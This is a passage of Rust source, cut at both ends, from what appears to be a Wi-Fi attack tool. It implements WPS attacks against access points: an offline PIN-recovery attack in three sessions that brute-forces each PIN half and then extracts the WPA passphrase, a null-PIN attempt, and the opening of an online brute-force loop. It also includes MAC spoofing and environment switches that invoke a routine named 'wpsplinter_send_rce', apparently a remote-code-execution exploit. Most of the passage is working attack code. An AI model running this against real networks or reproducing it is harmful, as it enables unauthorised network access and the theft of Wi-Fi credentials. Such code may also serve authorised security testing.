                eprintln!("[enrollee] assoc resp status={}", body.status);
                if body.status == 0 { assoc_ok = true; break; }
            }
        } else {
            eprintln!("[enrollee] assoc no response attempt {}", attempt);
        }
    }
    if !assoc_ok { eprintln!("[enrollee] assoc failed"); return false; }
    eprintln!("[enrollee] assoc ok");
    if std::env::var("ATLAS_WPS_FUZZ_RAW").is_ok() {
        wpsplinter_check(shared, reader, bssid, ctx, running, tx_opts, info);
        return false;
    }
    thread::sleep(Duration::from_millis(300));

    reader.drain();
    let eapol_start = build_eapol_start_frame(&bssid, &ctx.our_mac);
    tx_frame_repeat(shared, &eapol_start, tx_opts, 3);
    inc_frames_sent(info);

    let mut deadline = Instant::now() + params.eap_timeout * 4;
    let mut identity_responses = 0u32;
    let mut last_identity_sent: Option<Instant> = None;
    let mut last_identity_id: Option<u8> = None;
    let mut first_identity_at: Option<Instant> = None;
    while Instant::now() < deadline && running.load(Ordering::SeqCst) {
        let now = Instant::now();
        if std::env::var("ATLAS_WPSPLINTER_CHECK").is_ok() {
            if let Some(fi) = first_identity_at {
                if now >= fi + Duration::from_millis(700) { return true; }
            }
        }
        let wait = if let Some(ls) = last_identity_sent {
            let until_resend = (ls + Duration::from_millis(800)).saturating_duration_since(now);
            until_resend.max(Duration::from_millis(20)).min(Duration::from_millis(200))
        } else {
            deadline.saturating_duration_since(now).min(params.eap_timeout)
        };
        let Some(eap_data) = wait_for_eap(reader, &bssid, wait, running) else {
            let now = Instant::now();
            if let Some(ls) = last_identity_sent {
                if now >= ls + Duration::from_millis(800) {
                    if identity_responses > 10 { return false; }
                    let identity_resp = build_enrollee_eap_identity_response(ctx.eap_id);
                    let data_frame = build_data_frame(&bssid, &ctx.our_mac, &identity_resp);
                    tx_frame_repeat(shared, &data_frame, tx_opts, 1);
                    inc_frames_sent(info);
                    identity_responses += 1;
                    last_identity_sent = Some(now);
                    last_identity_id = Some(ctx.eap_id);
                }
            } else {
                tx_frame_repeat(shared, &eapol_start, tx_opts, 2);
                inc_frames_sent(info);
            }
            continue;
        };
        inc_frames_received(info);
        if eap_data.len() < 2 { continue; }
        ctx.eap_id = eap_data[1];
        if eap_data[0] == 4 { return false; }
        if let Some(wsc) = parse_eap_wsc(&eap_data) {
            if wsc.op_code == opcode::WSC_START {
                ctx.eap_id = wsc.id;
                return true;
            }
            if wsc.op_code == opcode::WSC_NACK {
                return false;
            }
        }
        if eap_data[0] == 1 && eap_data.len() >= 5 && eap_data[4] == 1 {
            let now = Instant::now();
            let should_send = match last_identity_sent {
                None => true,
                Some(ls) => now >= ls + Duration::from_millis(250) || last_identity_id != Some(ctx.eap_id),
            };
            if should_send {
                if identity_responses == 0 {
                    eprintln!("[enrollee] AP IdReq id={} raw_head={:02x?}", ctx.eap_id, &eap_data[..eap_data.len().min(40)]);
                }
                identity_responses += 1;
                if identity_responses == 1 { first_identity_at = Some(now); }
                if identity_responses > 10 { return false; }
                let identity_resp = build_enrollee_eap_identity_response(ctx.eap_id);
                let data_frame = build_data_frame(&bssid, &ctx.our_mac, &identity_resp);
                tx_frame_repeat(shared, &data_frame, tx_opts, 1);
                inc_frames_sent(info);
                last_identity_sent = Some(now);
                last_identity_id = Some(ctx.eap_id);
                if identity_responses == 1 {
                    deadline = Instant::now() + params.eap_timeout * 3;
                }
            }
        }
    }
    if identity_responses > 0 {
        set_status(info, WpsStatus::Locked);
        set_detail(info, "WPS locked or Enrollee role rejected (no WSC_Start)");
    } else {
        set_status(info, WpsStatus::Locked);
        set_detail(info, "WPS locked or silent (no EAP response)");
    }
    false
}

fn enrollee_send_and_wait(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ctx: &mut EnrolleeCtx,
    body: &[u8],
    expected: WpsMessageType,
    params: &WpsParams,
    running: &Arc<AtomicBool>,
    tx_opts: &TxOptions,
    info: &Arc<Mutex<WpsInfo>>,
) -> Option<WpsMessage> {
    let eap = build_eap_wsc_msg(ctx.eap_id, opcode::WSC_MSG, body);
    let frame = build_data_frame(&bssid, &ctx.our_mac, &eap);
    eprintln!("[enrollee] send expected={:?} eap_id={} frame_len={} body_len={} body_head={:02x?}", expected, ctx.eap_id, frame.len(), body.len(), &body[..body.len().min(40)]);
    reader.drain();
    let txres = shared.tx_frame(&frame, tx_opts);
    eprintln!("[enrollee] tx result={:?}", txres);
    tx_frame_repeat(shared, &frame, tx_opts, 2);
    inc_frames_sent(info);
    let deadline = Instant::now() + params.eap_timeout * 3;
    let mut start_resends = 0u32;
    while Instant::now() < deadline && running.load(Ordering::SeqCst) {
        let remaining = deadline.saturating_duration_since(Instant::now());
        let wait = remaining.min(params.eap_timeout);
        let Some(eap_data) = wait_for_eap(reader, &bssid, wait, running) else { continue; };
        inc_frames_received(info);
        if eap_data.len() < 2 { continue; }
        ctx.eap_id = eap_data[1];
        if eap_data[0] == 4 { return None; }
        if let Some(wsc) = parse_eap_wsc(&eap_data) {
            if wsc.op_code == opcode::WSC_START {
                start_resends += 1;
                if start_resends <= 2 {
                    tx_frame_repeat(shared, &frame, tx_opts, 2);
                    inc_frames_sent(info);
                }
                continue;
            }
            if wsc.op_code == opcode::WSC_NACK {
                return None;
            }
            if wsc.op_code != opcode::WSC_MSG { continue; }
            let Some(msg) = parse_wps_message(wsc.body) else { eprintln!("[enrollee] WSC op={} parse_msg failed len={}", wsc.op_code, eap_data.len()); continue; };
            let cm = tlv_find(wsc.body, attr::CONFIG_METHODS).and_then(|v| if v.len() == 2 { Some(u16::from_be_bytes([v[0], v[1]])) } else { None });
            let dpw = tlv_find(wsc.body, attr::DEVICE_PASSWORD_ID).and_then(|v| if v.len() == 2 { Some(u16::from_be_bytes([v[0], v[1]])) } else { None });
            eprintln!("[enrollee] WSC op={} id={} msg_type={:?} len={} err={:?} cfg_methods={:x?} dev_pw={:x?}", wsc.op_code, wsc.id, msg.msg_type, eap_data.len(), msg.config_error, cm, dpw);
            if msg.msg_type == WpsMessageType::M2D {
                let cm = tlv_find(wsc.body, attr::CONFIG_METHODS).and_then(|v| if v.len() == 2 { Some(u16::from_be_bytes([v[0], v[1]])) } else { None });
                let err = msg.config_error.unwrap_or(0);
                if err == 15 || err == 0x0f00 || err == 3840 {
                    set_status(info, WpsStatus::Locked);
                    set_detail(info, "WPS setup locked (M2D config_error=15)");
                    eprintln!("[enrollee] WPS setup locked (M2D err=15)");
                    return None;
                }
                if let Some(cm) = cm {
                    if cm & (0x0004 | 0x0008 | 0x0100) == 0 {
                        set_status(info, WpsStatus::Locked);
                        set_detail(info, &format!("WPS PIN not enabled (M2D err={} config_methods={:04x} PBC-only)", err, cm));
                        eprintln!("[enrollee] WPS PIN not enabled (M2D err={} cfg={:04x})", err, cm);
                        return None;
                    }
                }
                if let Some(rn) = msg.registrar_nonce {
                    ctx.r_nonce = rn;
                }
                let ack_body = build_wsc_ack(&ctx.e_nonce, &ctx.r_nonce);
                let mut ack_id = wsc.id;
                if std::env::var("ATLAS_ACK_IDPLUS1").is_ok() { ack_id = ack_id.wrapping_add(1); }
                let ack_eap = build_eap_wsc_msg(ack_id, opcode::WSC_ACK, &ack_body);
                let ack_frame = build_data_frame(&bssid, &ctx.our_mac, &ack_eap);
                eprintln!("[enrollee] sending WSC_ACK id={} (req {}) len={} rnonce={:02x?} enonce_eq={} ack_body={:02x?}", ack_id, wsc.id, ack_frame.len(), &ctx.r_nonce[..4], msg.enrollee_nonce == Some(ctx.e_nonce), &ack_eap);
                reader.drain();
                tx_frame_repeat(shared, &ack_frame, tx_opts, 3);
                inc_frames_sent(info);
                if std::env::var("ATLAS_RESEND_M1_AFTER_ACK").is_ok() {
                    ctx.eap_id = ctx.eap_id.wrapping_add(1);
                    let again = build_eap_wsc_msg(ctx.eap_id, opcode::WSC_MSG, body);
                    let again_frame = build_data_frame(&bssid, &ctx.our_mac, &again);
                    tx_frame_repeat(shared, &again_frame, tx_opts, 1);
                    inc_frames_sent(info);
                }
                continue;
            }
            if msg.msg_type == expected {
                ctx.eap_id = wsc.id;
                return Some(msg);
            }
            if msg.msg_type == expected_out_of_order_retransmit(expected) {
                tx_frame_repeat(shared, &frame, tx_opts, 2);
                inc_frames_sent(info);
                continue;
            }
        }
    }
    None
}

fn expected_out_of_order_retransmit(_expected: WpsMessageType) -> WpsMessageType {
    WpsMessageType::M1
}

fn enrollee_start_to_m4(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ssid: &str,
    our_mac: MacAddress,
    ehash1: &[u8; 32],
    ehash2: &[u8; 32],
    params: &WpsParams,
    running: &Arc<AtomicBool>,
    tx_opts: &TxOptions,
    info: &Arc<Mutex<WpsInfo>>,
    ap_capability: u16,
    ap_rates: &[u8],
    attack_id: AttackId,
    events: &Arc<EventRing<WpsEvent>>,
    start: Instant,
) -> Option<(EnrolleeCtx, WpsMessage)> {
    let mut ctx = EnrolleeCtx::new(our_mac)?;
    if !enrollee_connect(shared, reader, bssid, ssid, &mut ctx, params, running, tx_opts, info, ap_capability, ap_rates, attack_id) {
        eprintln!("[enrollee] connect failed");
        return None;
    }
    eprintln!("[enrollee] connected; WSC_Start received");
    if std::env::var("ATLAS_WPSPLINTER_CHECK").is_ok() {
        wpsplinter_check(shared, reader, bssid, &ctx, running, tx_opts, info);
        return None;
    }
    if std::env::var("ATLAS_WPSPLINTER_RCE").is_ok() {
        wpsplinter_send_rce(shared, reader, bssid, &ctx, running, tx_opts, info, params.eap_timeout);
        return None;
    }
    let mut m1p = WpsM1Params::default();
    m1p.enrollee_nonce = ctx.e_nonce;
    m1p.mac_address = *ctx.our_mac.as_bytes();
    m1p.public_key = ctx.pubkey.clone();
    m1p.uuid_e = ctx.uuid_e;
    if let Ok(v) = std::env::var("ATLAS_DPWID") { if let Ok(n) = u16::from_str_radix(&v, 16) { m1p.device_password_id = n; } }
    if let Ok(v) = std::env::var("ATLAS_WPSSTATE") { if let Ok(n) = u8::from_str_radix(&v, 16) { m1p.wps_state = n; } }
    if let Ok(v) = std::env::var("ATLAS_CFGMETHODS") { if let Ok(n) = u16::from_str_radix(&v, 16) { m1p.config_methods = n; } }
    if let Ok(v) = std::env::var("ATLAS_AUTHFLAGS") { if let Ok(n) = u16::from_str_radix(&v, 16) { m1p.auth_type_flags = n; } }
    if let Ok(v) = std::env::var("ATLAS_ENCRFLAGS") { if let Ok(n) = u16::from_str_radix(&v, 16) { m1p.encryption_type_flags = n; } }
    if let Ok(v) = std::env::var("ATLAS_RFBANDS") { if let Ok(n) = u8::from_str_radix(&v, 16) { m1p.rf_bands = n; } }
    let mut m1 = build_m1(&m1p);
    if std::env::var("ATLAS_M1_V20").is_ok() && m1.len() >= 5 { m1[4] = 0x20; }
    m1.extend_from_slice(&[0x10, 0x49, 0x00, 0x06, 0x00, 0x37, 0x2A, 0x00, 0x01, 0x20]);
    if std::env::var("ATLAS_DUMP_M1").is_ok() {
        let mut p = 0usize; let mut tl = Vec::new();
        while p + 4 <= m1.len() {
            let t = u16::from_be_bytes([m1[p], m1[p+1]]);
            let l = u16::from_be_bytes([m1[p+2], m1[p+3]]) as usize;
            if p + 4 + l > m1.len() { tl.push((format!("{:04x}", t), l, "TRUNC".to_string())); break; }
            tl.push((format!("{:04x}", t), l, m1[p+4..p+4+l.min(8)].iter().map(|b| format!("{:02x}", b)).collect::<String>()));
            p += 4 + l;
        }
        eprintln!("[enrollee] M1 tlvs={:?}", tl);
    }
    if std::env::var("ATLAS_M1_IDPLUS1").is_ok() { ctx.eap_id = ctx.eap_id.wrapping_add(1); }
    let m2 = match enrollee_send_and_wait(shared, reader, bssid, &mut ctx, &m1, WpsMessageType::M2, params, running, tx_opts, info) {
        Some(m) => { eprintln!("[enrollee] M2 received"); m }
        None => { eprintln!("[enrollee] M2 failed"); return None; }
    };
    let ap_pub = m2.public_key.clone()?;
    let r_nonce = m2.registrar_nonce?;
    if ap_pub.len() != 192 { return None; }
    ctx.ap_pub = ap_pub;
    ctx.r_nonce = r_nonce;
    let shared_secret = wps_dh_shared_secret(&ctx.privkey, &ctx.ap_pub)?;
    let keys = wps_derive_keys(&shared_secret, &ctx.e_nonce, ctx.our_mac.as_bytes(), &ctx.r_nonce)?;
    ctx.authkey = keys.auth_key;
    ctx.keywrapkey = keys.key_wrap_key;
    let _ = verify_enrollee_auth(&ctx, &m2.raw_body, &m1);
    ctx.last_body = m2.raw_body.clone();

    let mut m3 = build_m3(&ctx.r_nonce, ehash1, ehash2);
    if !patch_enrollee_auth(&ctx, &mut m3, &ctx.last_body) { return None; }
    let m4 = match enrollee_send_and_wait(shared, reader, bssid, &mut ctx, &m3, WpsMessageType::M4, params, running, tx_opts, info) {
        Some(m) => { eprintln!("[enrollee] M4 received"); m }
        None => { eprintln!("[enrollee] M4 failed"); return None; }
    };
    ctx.last_body = m4.raw_body.clone();
    push_event(shared, events, start, WpsEventKind::MessageReceived { msg_type: WpsMessageType::M4 }, attack_id);
    Some((ctx, m4))
}

fn enrollee_encrypted_blob(ctx: &EnrolleeCtx, nonce_type: u16, nonce: &[u8; 16]) -> Option<Vec<u8>> {
    let inner = build_encrypted_settings_inner(nonce_type, nonce, &ctx.authkey)?;
    let padded = pad_to_aes_block(&inner);
    let mut iv = [0u8; 16];
    getrandom::getrandom(&mut iv).ok()?;
    let encrypted = wps_aes_encrypt(&ctx.keywrapkey, &iv, &padded)?;
    let mut blob = Vec::with_capacity(16 + encrypted.len());
    blob.extend_from_slice(&iv);
    blob.extend_from_slice(&encrypted);
    Some(blob)
}

fn enrollee_cleanup(shared: &SharedAdapter, bssid: MacAddress, ctx: &EnrolleeCtx, tx_opts: &TxOptions, info: &Arc<Mutex<WpsInfo>>) {
    let disassoc = frames::build_disassoc(&ctx.our_mac, &bssid, &bssid, ReasonCode::DisassocLeaving);
    tx_frame_repeat(shared, &disassoc, tx_opts, 2);
    inc_frames_sent(info);
}

fn brute_pin_half(authkey: &[u8; 32], r_hash: &[u8; 32], r_snonce: &[u8; 16], our_pub: &[u8], ap_pub: &[u8], half2: bool, pin1: u32) -> Option<(String, String)> {
    for n in 0..=if half2 { 999u32 } else { 9999u32 } {
        let (half, full) = if half2 {
            let pin7 = pin1 * 1000 + n;
            let chk = wps_pin_checksum(pin7);
            (format!("{:03}{}", n, chk), format!("{:04}{:03}{}", pin1, n, chk))
        } else {
            let h = format!("{:04}", n);
            (h.clone(), h)
        };
        let psk = wps_hmac_sha256(authkey, half.as_bytes())?;
        let expected = wps_hmac_sha256_multi(authkey, &[r_snonce, &psk[..16], our_pub, ap_pub])?;
        if expected == *r_hash {
            return Some((full, half));
        }
    }
    None
}

fn run_enrollee_offline(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ssid: &str,
    params: &WpsParams,
    info: &Arc<Mutex<WpsInfo>>,
    events: &Arc<EventRing<WpsEvent>>,
    running: &Arc<AtomicBool>,
    start: Instant,
    tx_opts: &TxOptions,
    ap_capability: u16,
    ap_rates: &[u8],
    attack_id: AttackId,
) {
    if !running.load(Ordering::SeqCst) { return; }
    thread::sleep(Duration::from_millis(700));
    set_phase(shared, info, WpsPhase::M1Received, attack_id);
    set_detail(info, "Enrollee offline PIN attack — session 1 for R-Hash1");
    let our_mac = if std::env::var("ATLAS_SPOOF_MAC").is_ok() {
        let mut b = [0u8; 6];
        let _ = getrandom::getrandom(&mut b);
        b[0] = 0x02; b[5] &= 0xfe; b[5] |= 0x02;
        MacAddress(b)
    } else { shared.mac() };
    eprintln!("[enrollee] using mac {}", our_mac);

    let zero = [0u8; 32];
    let Some((ctx1, m4_1)) = enrollee_start_to_m4(shared, reader, bssid, ssid, our_mac, &zero, &zero, params, running, tx_opts, info, ap_capability, ap_rates, attack_id, events, start) else {
        return;
    };
    let Some(r_hash1) = m4_1.r_hash1 else { enrollee_cleanup(shared, bssid, &ctx1, tx_opts, info); return; };
    let Some(r_hash2) = m4_1.r_hash2 else { enrollee_cleanup(shared, bssid, &ctx1, tx_opts, info); return; };
    let Some(enc1) = m4_1.encrypted_settings.as_ref() else { enrollee_cleanup(shared, bssid, &ctx1, tx_opts, info); return; };
    let Some(plain1) = decrypt_encrypted_settings(&ctx1.keywrapkey, &ctx1.authkey, enc1) else { enrollee_cleanup(shared, bssid, &ctx1, tx_opts, info); return; };
    let Some(rs1_raw) = tlv_find(&plain1, attr::R_SNONCE1) else { enrollee_cleanup(shared, bssid, &ctx1, tx_opts, info); return; };
    if rs1_raw.len() != 16 { enrollee_cleanup(shared, bssid, &ctx1, tx_opts, info); return; }
    let mut rs1 = [0u8; 16]; rs1.copy_from_slice(rs1_raw);
    let Some((pin1_str, _)) = brute_pin_half(&ctx1.authkey, &r_hash1, &rs1, &ctx1.pubkey, &ctx1.ap_pub, false, 0) else {
        enrollee_cleanup(shared, bssid, &ctx1, tx_opts, info);
        return;
    };
    let pin1: u32 = pin1_str.parse().ok().unwrap_or(0);
    eprintln!("[enrollee] PIN half1 recovered offline: {}", pin1_str);
    set_detail(info, &format!("PIN half1 recovered offline: {}", pin1_str));
    enrollee_cleanup(shared, bssid, &ctx1, tx_opts, info);
    thread::sleep(Duration::from_millis(600));

    // Session 2: send correct EHash1, get M4/M6, recover R-S2 and PIN half2 offline.
    let mut es1 = [0u8; 16];
    getrandom::getrandom(&mut es1).ok();
    let psk1 = wps_hmac_sha256(&ctx1.authkey, pin1_str.as_bytes());
    // Re-derive AuthKey after fresh session; EHash1 must use new session's keys.
    let mut ctx2 = match EnrolleeCtx::new(our_mac) { Some(c) => c, None => return };
    if !enrollee_connect(shared, reader, bssid, ssid, &mut ctx2, params, running, tx_opts, info, ap_capability, ap_rates, attack_id) {
        return;
    }
    let mut m1p = WpsM1Params::default();
    m1p.enrollee_nonce = ctx2.e_nonce;
    m1p.mac_address = *ctx2.our_mac.as_bytes();
    m1p.public_key = ctx2.pubkey.clone();
    m1p.uuid_e = ctx2.uuid_e;
    let mut m1 = build_m1(&m1p);
    m1.extend_from_slice(&[0x10, 0x49, 0x00, 0x06, 0x00, 0x37, 0x2A, 0x00, 0x01, 0x20]);
    let Some(m2) = enrollee_send_and_wait(shared, reader, bssid, &mut ctx2, &m1, WpsMessageType::M2, params, running, tx_opts, info) else { return; };
    let Some(ap_pub) = m2.public_key.clone() else { return; };
    let Some(r_nonce) = m2.registrar_nonce else { return; };
    ctx2.ap_pub = ap_pub; ctx2.r_nonce = r_nonce;
    let Some(shared_secret) = wps_dh_shared_secret(&ctx2.privkey, &ctx2.ap_pub) else { return; };
    let Some(keys) = wps_derive_keys(&shared_secret, &ctx2.e_nonce, ctx2.our_mac.as_bytes(), &ctx2.r_nonce) else { return; };
    ctx2.authkey = keys.auth_key; ctx2.keywrapkey = keys.key_wrap_key;
    ctx2.last_body = m2.raw_body.clone();
    let Some(psk1_new) = wps_hmac_sha256(&ctx2.authkey, pin1_str.as_bytes()) else { return; };
    let _ = psk1;
    let Some(ehash1) = wps_hmac_sha256_multi(&ctx2.authkey, &[&es1, &psk1_new[..16], &ctx2.pubkey, &ctx2.ap_pub]) else { return; };
    let mut m3 = build_m3(&ctx2.r_nonce, &ehash1, &zero);
    if !patch_enrollee_auth(&ctx2, &mut m3, &ctx2.last_body) { return; }
    let Some(m4) = enrollee_send_and_wait(shared, reader, bssid, &mut ctx2, &m3, WpsMessageType::M4, params, running, tx_opts, info) else { return; };
    ctx2.last_body = m4.raw_body.clone();
    let Some(enc_m5) = enrollee_encrypted_blob(&ctx2, attr::E_SNONCE1, &es1) else { return; };
    let mut m5 = build_m5(&ctx2.r_nonce, &enc_m5);
    if !patch_enrollee_auth(&ctx2, &mut m5, &ctx2.last_body) { return; }
    let Some(m6) = enrollee_send_and_wait(shared, reader, bssid, &mut ctx2, &m5, WpsMessageType::M6, params, running, tx_opts, info) else {
        enrollee_cleanup(shared, bssid, &ctx2, tx_opts, info);
        return;
    };
    let Some(r_hash2b) = m4.r_hash2 else { enrollee_cleanup(shared, bssid, &ctx2, tx_opts, info); return; };
    let Some(enc6) = m6.encrypted_settings.as_ref() else { enrollee_cleanup(shared, bssid, &ctx2, tx_opts, info); return; };
    let Some(plain6) = decrypt_encrypted_settings(&ctx2.keywrapkey, &ctx2.authkey, enc6) else { enrollee_cleanup(shared, bssid, &ctx2, tx_opts, info); return; };
    let Some(rs2_raw) = tlv_find(&plain6, attr::R_SNONCE2) else { enrollee_cleanup(shared, bssid, &ctx2, tx_opts, info); return; };
    if rs2_raw.len() != 16 { enrollee_cleanup(shared, bssid, &ctx2, tx_opts, info); return; }
    let mut rs2 = [0u8; 16]; rs2.copy_from_slice(rs2_raw);
    let Some((full_pin, _)) = brute_pin_half(&ctx2.authkey, &r_hash2b, &rs2, &ctx2.pubkey, &ctx2.ap_pub, true, pin1) else {
        enrollee_cleanup(shared, bssid, &ctx2, tx_opts, info);
        return;
    };
    eprintln!("[enrollee] Full PIN recovered offline: {}", full_pin);
    set_detail(info, &format!("Full PIN recovered offline: {}", full_pin));
    enrollee_cleanup(shared, bssid, &ctx2, tx_opts, info);
    thread::sleep(Duration::from_millis(600));

    // Session 3: full Enrollee exchange with the recovered PIN to obtain the WPA PSK from M8.
    let mut es1b = [0u8; 16];
    let mut es2b = [0u8; 16];
    getrandom::getrandom(&mut es1b).ok();
    getrandom::getrandom(&mut es2b).ok();
    let mut ctx3 = match EnrolleeCtx::new(our_mac) { Some(c) => c, None => return };
    if !enrollee_connect(shared, reader, bssid, ssid, &mut ctx3, params, running, tx_opts, info, ap_capability, ap_rates, attack_id) { return; }
    let mut m1p = WpsM1Params::default();
    m1p.enrollee_nonce = ctx3.e_nonce;
    m1p.mac_address = *ctx3.our_mac.as_bytes();
    m1p.public_key = ctx3.pubkey.clone();
    m1p.uuid_e = ctx3.uuid_e;
    let mut m1 = build_m1(&m1p);
    m1.extend_from_slice(&[0x10, 0x49, 0x00, 0x06, 0x00, 0x37, 0x2A, 0x00, 0x01, 0x20]);
    let Some(m2) = enrollee_send_and_wait(shared, reader, bssid, &mut ctx3, &m1, WpsMessageType::M2, params, running, tx_opts, info) else { return; };
    let Some(ap_pub) = m2.public_key.clone() else { return; };
    let Some(r_nonce) = m2.registrar_nonce else { return; };
    ctx3.ap_pub = ap_pub; ctx3.r_nonce = r_nonce;
    let Some(shared_secret) = wps_dh_shared_secret(&ctx3.privkey, &ctx3.ap_pub) else { return; };
    let Some(keys) = wps_derive_keys(&shared_secret, &ctx3.e_nonce, ctx3.our_mac.as_bytes(), &ctx3.r_nonce) else { return; };
    ctx3.authkey = keys.auth_key; ctx3.keywrapkey = keys.key_wrap_key;
    ctx3.last_body = m2.raw_body.clone();
    let half2_bytes = &full_pin.as_bytes()[4..8];
    let Some(psk1) = wps_hmac_sha256(&ctx3.authkey, full_pin.as_bytes()[0..4].as_ref()) else { return; };
    let Some(psk2) = wps_hmac_sha256(&ctx3.authkey, half2_bytes) else { return; };
    let Some(ehash1) = wps_hmac_sha256_multi(&ctx3.authkey, &[&es1b, &psk1[..16], &ctx3.pubkey, &ctx3.ap_pub]) else { return; };
    let Some(ehash2) = wps_hmac_sha256_multi(&ctx3.authkey, &[&es2b, &psk2[..16], &ctx3.pubkey, &ctx3.ap_pub]) else { return; };
    let mut m3 = build_m3(&ctx3.r_nonce, &ehash1, &ehash2);
    if !patch_enrollee_auth(&ctx3, &mut m3, &ctx3.last_body) { return; }
    let Some(m4) = enrollee_send_and_wait(shared, reader, bssid, &mut ctx3, &m3, WpsMessageType::M4, params, running, tx_opts, info) else { return; };
    ctx3.last_body = m4.raw_body.clone();
    let Some(enc_m5) = enrollee_encrypted_blob(&ctx3, attr::E_SNONCE1, &es1b) else { return; };
    let mut m5 = build_m5(&ctx3.r_nonce, &enc_m5);
    if !patch_enrollee_auth(&ctx3, &mut m5, &ctx3.last_body) { return; }
    let Some(m6) = enrollee_send_and_wait(shared, reader, bssid, &mut ctx3, &m5, WpsMessageType::M6, params, running, tx_opts, info) else { return; };
    ctx3.last_body = m6.raw_body.clone();
    let Some(enc_m7) = enrollee_encrypted_blob(&ctx3, attr::E_SNONCE2, &es2b) else { return; };
    let mut m7 = build_m7(&ctx3.r_nonce, &enc_m7);
    if !patch_enrollee_auth(&ctx3, &mut m7, &ctx3.last_body) { return; }
    let Some(m8) = enrollee_send_and_wait(shared, reader, bssid, &mut ctx3, &m7, WpsMessageType::M8, params, running, tx_opts, info) else { return; };
    let Some(enc8) = m8.encrypted_settings.as_ref() else { return; };
    let Some(plain8) = decrypt_encrypted_settings(&ctx3.keywrapkey, &ctx3.authkey, enc8) else { return; };
    let Some((psk, _ssid)) = extract_credentials_from_settings(&plain8) else { return; };
    {
        let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
        i.pin_found = Some(full_pin.clone());
        i.psk_found = Some(psk.clone());
    }
    set_status(info, WpsStatus::Success);
    push_event(shared, events, start, WpsEventKind::PinSuccess { pin: full_pin, psk }, attack_id);
    let disassoc = frames::build_disassoc(&ctx3.our_mac, &bssid, &bssid, ReasonCode::DisassocLeaving);
    let _ = shared.tx_frame(&disassoc, tx_opts);
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Null PIN — single exchange with "00000000"
// ═══════════════════════════════════════════════════════════════════════════════

fn run_single_pin(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ssid: &str,
    params: &WpsParams,
    session: &mut WpsSession,
    info: &Arc<Mutex<WpsInfo>>,
    events: &Arc<EventRing<WpsEvent>>,
    running: &Arc<AtomicBool>,
    start: Instant,
    tx_opts: &TxOptions,
    pin: &str,
    ap_capability: u16,
    ap_rates: &[u8],
    attack_id: AttackId,
) {
    session.reset_for_new_attempt();
    session.pin = pin.to_string();
    push_event(shared, events, start, WpsEventKind::PinAttempt {
        pin: pin.to_string(),
        attempt: 1,
    }, attack_id);
    set_phase(shared, info, WpsPhase::NullPin, attack_id);
    let result = wps_single_exchange(
        shared, reader, bssid, ssid, params, session, info, events, running, start, tx_opts, 2,
        ap_capability, ap_rates, attack_id,
    );
    match result {
        ExchangeResult::PinCorrect { psk } => {
            set_status(info, WpsStatus::Success);
            let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
            i.pin_found = Some(pin.to_string());
            i.psk_found = Some(psk.clone());
            push_event(shared, events, start, WpsEventKind::PinSuccess {
                pin: pin.to_string(),
                psk,
            }, attack_id);
        }
        ExchangeResult::Locked => set_status(info, WpsStatus::Locked),
        ExchangeResult::Stopped => set_status(info, WpsStatus::Stopped),
        _ => {
            let current = info.lock().unwrap_or_else(|e| e.into_inner()).status;
            if matches!(current, WpsStatus::InProgress) {
                set_status(info, WpsStatus::PinWrong);
            }
        }
    }
    send_disassoc(shared, bssid, tx_opts, info, events, start, attack_id);
}

fn run_null_pin(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ssid: &str,
    params: &WpsParams,
    session: &mut WpsSession,
    info: &Arc<Mutex<WpsInfo>>,
    events: &Arc<EventRing<WpsEvent>>,
    running: &Arc<AtomicBool>,
    start: Instant,
    tx_opts: &TxOptions,
    ap_capability: u16,
    ap_rates: &[u8],
    attack_id: AttackId,
) {
    session.reset_for_new_attempt();
    session.pin = "00000000".to_string();

    push_event(shared, events, start, WpsEventKind::PinAttempt {
        pin: "00000000".to_string(),
        attempt: 1,
    }, attack_id);
    set_phase(shared, info, WpsPhase::NullPin, attack_id);

    let result = wps_single_exchange(
        shared, reader, bssid, ssid, params, session, info, events, running, start, tx_opts, 2,
        ap_capability, ap_rates, attack_id,
    );

    match result {
        ExchangeResult::PinCorrect { psk } => {
            set_status(info, WpsStatus::Success);
            let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
            i.pin_found = Some("00000000".to_string());
            i.psk_found = Some(psk.clone());
            push_event(shared, events, start, WpsEventKind::PinSuccess {
                pin: "00000000".to_string(),
                psk,
            }, attack_id);
        }
        _ => {
            push_event(shared, events, start, WpsEventKind::NullPinFailed, attack_id);
            // Don't overwrite specific failure statuses set by wps_single_exchange
            let current = info.lock().unwrap_or_else(|e| e.into_inner()).status;
            if matches!(current, WpsStatus::InProgress) {
                set_status(info, WpsStatus::PinWrong);
            }
        }
    }

    send_disassoc(shared, bssid, tx_opts, info, events, start, attack_id);
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Brute Force — Phase 1 (10K) + Phase 2 (1K)
// ═══════════════════════════════════════════════════════════════════════════════

fn run_brute_force(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ssid: &str,
    params: &WpsParams,
    session: &mut WpsSession,
    info: &Arc<Mutex<WpsInfo>>,
    events: &Arc<EventRing<WpsEvent>>,
    running: &Arc<AtomicBool>,
    start: Instant,
    tx_opts: &TxOptions,
    ap_capability: u16,
    ap_rates: &[u8],
    attack_id: AttackId,
) {
    let max_attempts = if params.max_attempts > 0 { params.max_attempts } else { 11000 };

    // Parse starting PIN for resume
    let (mut start_half1, mut start_half2): (u16, u16) = (0, 0);
    if let Some(ref pin_str) = params.start_pin {
        if let Ok(pv) = pin_str.parse::<u32>() {
            start_half1 = (pv / 10000) as u16;
            start_half2 = ((pv / 10) % 1000) as u16;
        }
    }

    let mut attempts: u32 = 0;
    let mut found_half1: Option<u16> = None;

    // Skip to Phase 2 if resuming with half2 > 0
    if start_half2 > 0 {
        found_half1 = Some(start_half1);
        let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
        i.half1_found = true;
        i.half1_pin = format!("{:04}", start_half1);
    }

    // ── Phase 1: Find first 4 digits ──
    if found_half1.is_none() {
        set_phase(shared, info, WpsPhase::BruteForcePhase1, attack_id);
